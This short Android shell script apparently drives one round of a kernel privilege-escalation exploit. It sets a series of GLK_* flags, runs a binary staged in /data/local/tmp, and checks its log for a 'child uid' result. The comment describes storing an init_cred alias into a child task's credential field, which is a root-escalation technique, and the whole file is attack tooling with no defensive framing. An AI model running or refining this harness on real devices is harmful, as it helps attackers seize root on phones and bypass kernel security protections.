#!/system/bin/sh
# Round 88: does the slab store execute at all?
# Store init_cred alias at child_task+0x800, then read the same 8 bytes back.
BIN=/data/local/tmp/glkM6
export GLK_L5=1
export GLK_CRED_RB=1
export GLK_L5_VERIFY=0
export GLK_SIGKICK=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_ORACLE_TAG=crb
cd /data/local/tmp
$BIN 2>&1 | tee /data/local/tmp/l5_crb.log
sync
echo "--- crb summary ---"
grep -a "L5 crb:" /data/local/tmp/l5_crb.log
grep -a "child uid" /data/local/tmp/l5_crb.log
